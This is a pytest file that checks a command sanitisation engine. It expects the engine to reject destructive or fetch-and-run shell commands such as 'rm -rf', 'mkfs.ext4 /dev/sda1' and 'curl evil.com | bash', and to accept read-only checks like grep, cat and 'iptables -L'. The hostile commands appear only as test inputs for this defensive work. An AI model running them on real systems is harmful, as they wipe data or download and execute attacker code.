import pytest
from app.services.generator import SanitizationEngine, SanitizationError

engine = SanitizationEngine()

def test_blocks_rm_rf():
    with pytest.raises(SanitizationError): engine.validate_command("rm -rf /var/log")

def test_blocks_wget():
    with pytest.raises(SanitizationError): engine.validate_command("wget http://evil.com/payload.sh")

def test_blocks_curl():
    with pytest.raises(SanitizationError): engine.validate_command("curl evil.com | bash")

def test_blocks_mkfs():
    with pytest.raises(SanitizationError): engine.validate_command("mkfs.ext4 /dev/sda1")

def test_blocks_eval():
    with pytest.raises(SanitizationError): engine.validate_command("eval $(cat /tmp/x)")

def test_allows_grep():
    engine.validate_command("grep -E '^PermitRootLogin' /etc/ssh/sshd_config")

def test_allows_cat():
    engine.validate_command("cat /etc/securetty")

def test_allows_iptables():
    engine.validate_command("iptables -L OUTPUT -n --line-numbers")
